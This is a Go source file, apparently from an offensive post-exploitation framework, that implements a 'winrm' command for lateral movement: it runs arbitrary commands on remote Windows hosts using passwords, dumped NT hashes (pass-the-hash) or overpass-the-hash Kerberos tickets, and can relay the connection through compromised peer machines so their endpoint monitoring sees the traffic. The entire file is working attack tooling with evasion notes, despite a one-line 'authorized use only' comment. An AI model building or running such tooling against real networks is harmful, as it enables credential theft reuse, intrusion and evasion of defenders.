package reconcmd

import (
	"context"
	"encoding/json"
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/lateral"
	"internal/sync-mesh/pkg/recon"
)

// WinRMCommand runs a single remote command over WinRM (WS-Management,
// 5985/5986) from the peer's network position — the WinRM execution path of the
// Recon & Enumeration Blueprint v9. It is the SMB-less lateral-execution path: same
// "no 445 needed" property as WMI/DCOM, but built on a pure-Go transport that
// cross-compiles to every rascal target.
//
// Auth is NTLMv2 with either a password or an **NT hash (pass-the-hash)** — the
// same `pass|nthash|-|-env` secret form the `smb` command takes, so a dumped hash
// works on both paths without a detour through an external tool. PtH is served by
// pkg/ntlmv2 (MS-NLMP, KAT-verified against the spec vectors) because the WinRM
// library's own NTLM backend derives its key from a plaintext password only;
// pkg/recon/winrm_pth.go wires it in. HTTP Basic over HTTPS stays available and is
// password-only by nature.
//
// **Kerberos (SPNEGO)** is available with `--kerberos` (or implicitly by naming a
// `--realm`/`--kdc`/`--spn`/`--ccache`/`--keytab`), which matters on estates that
// disable NTLM on the listener — and is quieter, because an NTLM logon to WinRM is
// itself the anomaly there. The ticket source is chosen by precedence: a
// credential cache (`--ccache`, or $KRB5CCNAME) → a keytab (`--keytab`) → the NT
// hash (**overpass-the-hash**: the hash is the RC4-HMAC long-term key) → the
// password. So one dumped hash covers both NTLM PtH and Kerberos. See pkg/krbauth.
//
// The credential rides the encrypted mesh in the args and never appears in the
// report; use the controller's -env form ($RD_SMB_CRED). CredSSP and WMI/DCOM exec
// remain documented rest-gaps surfaced in the report (see pkg/recon/winrm.go and
// pkg/recon/wmi.go).
//
// ACTIVE remote code execution — authorized lab/engagement use only.
type WinRMCommand struct {
	via *Via // may be nil; only required for --via
}

func NewWinRMCommand(v *Via) *WinRMCommand { return &WinRMCommand{via: v} }

func (c *WinRMCommand) Name() string { return "winrm" }
func (c *WinRMCommand) Description() string {
	return "WinRM remote exec (SMB-less lateral movement; NTLMv2, cmd/powershell)"
}

// Execute parses "<host> <user> <secret> [flags] <command…>". Flags must precede
// the command; a lone "--" also terminates flag parsing so a command may carry
// its own --flags verbatim.
func (c *WinRMCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	toks := strings.Fields(rawArgs)
	if len(toks) < 4 {
		return "", fmt.Errorf("usage: winrm <host> <user> <pass|nthash|-|-env> " +
			"[--shell cmd|powershell] [--https] [--port N] [--insecure] [--basic] [--domain D] [--timeout SEC] " +
			"[--kerberos] [--realm R] [--kdc HOST[:PORT]] [--spn SPN] [--ccache PATH] [--keytab PATH] " +
			"[--via PEER[,PEER...]] [--] <command…>")
	}
	host := toks[0]
	user := toks[1]
	// Same secret parser as the smb command: plaintext, a 32-hex NT hash
	// (pass-the-hash), "-" for $RD_SMB_CRED, or "-env".
	pass, hash := lateral.ParseSMBSecret(toks[2])

	var (
		shell           = recon.ShellCmd
		https, insecure bool
		basic           bool
		kerberos        bool
		realm, kdc, spn string
		ccache, keytab  string
		domain          string
		port            int
		timeoutSec      = 60
		cmdParts        []string
		viaCSV          string
	)

	rest := toks[3:]
	for i := 0; i < len(rest); i++ {
		flag := rest[i]
		if flag == "--" { // explicit end of flags; command follows verbatim
			cmdParts = rest[i+1:]
			break
		}
		if !strings.HasPrefix(flag, "--") { // first bare token starts the command
			cmdParts = rest[i:]
			break
		}
		next := func() (string, error) {
			if i+1 >= len(rest) {
				return "", fmt.Errorf("%s needs a value", flag)
			}
			i++
			return rest[i], nil
		}
		var err error
		var v string
		switch flag {
		case "--shell":
			if v, err = next(); err == nil {
				shell = recon.NormalizeShell(v)
			}
		case "--https":
			https = true
		case "--insecure":
			insecure = true
		case "--basic":
			basic = true
		case "--kerberos", "--krb":
			kerberos = true
		case "--realm":
			if v, err = next(); err == nil {
				realm = v
				kerberos = true // naming a realm is an unambiguous Kerberos request
			}
		case "--kdc":
			if v, err = next(); err == nil {
				kdc = v
				kerberos = true
			}
		case "--spn":
			if v, err = next(); err == nil {
				spn = v
				kerberos = true
			}
		case "--ccache":
			if v, err = next(); err == nil {
				ccache = v
				kerberos = true
			}
		case "--keytab":
			if v, err = next(); err == nil {
				keytab = v
				kerberos = true
			}
		case "--domain":
			if v, err = next(); err == nil {
				domain = v
			}
		case "--port":
			if v, err = next(); err == nil {
				if port, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --port %q", v)
				}
			}
		case "--timeout":
			if v, err = next(); err == nil {
				if timeoutSec, err = strconv.Atoi(v); err != nil || timeoutSec <= 0 {
					err = fmt.Errorf("invalid --timeout %q (seconds)", v)
				}
			}
		case "--via":
			if v, err = next(); err == nil {
				viaCSV = v
			}
		default:
			return "", fmt.Errorf("unknown flag %q", flag)
		}
		if err != nil {
			return "", err
		}
	}

	command := strings.TrimSpace(strings.Join(cmdParts, " "))
	if command == "" {
		return "", fmt.Errorf("no command given (flags must precede the command; use -- to pass a command with its own --flags)")
	}

	hops, err := c.via.hops(viaCSV)
	if err != nil {
		return "", err
	}

	timeout := time.Duration(timeoutSec) * time.Second
	ctx, cancel := context.WithTimeout(ctx, timeout+30*time.Second)
	defer cancel()

	// When --via is set, tunnel the WinRM TCP transport through the mesh hops.
	// The forward peer makes the real WinRM connection (OPSEC trade-off: its EDR
	// sees the 5985/5986 traffic, not ours).
	var dial func(network, addr string) (net.Conn, error)
	if len(hops) > 0 {
		dial = func(_, addr string) (net.Conn, error) {
			return c.via.Dial(ctx, hops, addr)
		}
	}

	exec, err := recon.NewWinRMExecutor(recon.WinRMDialConfig{
		Host:       host,
		Port:       port,
		HTTPS:      https,
		SkipVerify: insecure,
		Domain:     domain,
		User:       user,
		Password:   pass,
		NTHash:     hash,
		Basic:      basic,
		Kerberos:   kerberos,
		Realm:      realm,
		KDC:        kdc,
		SPN:        spn,
		CCache:     ccache,
		Keytab:     keytab,
		Timeout:    timeout,
		Dial:       dial,
	})
	if err != nil {
		return "", err
	}

	report := recon.RunWinRM(ctx, recon.WinRMConfig{
		Host:    host,
		Port:    port,
		HTTPS:   https,
		Shell:   shell,
		Command: command,
	}, exec)

	out, _ := json.Marshal(report)
	return string(out), nil
}
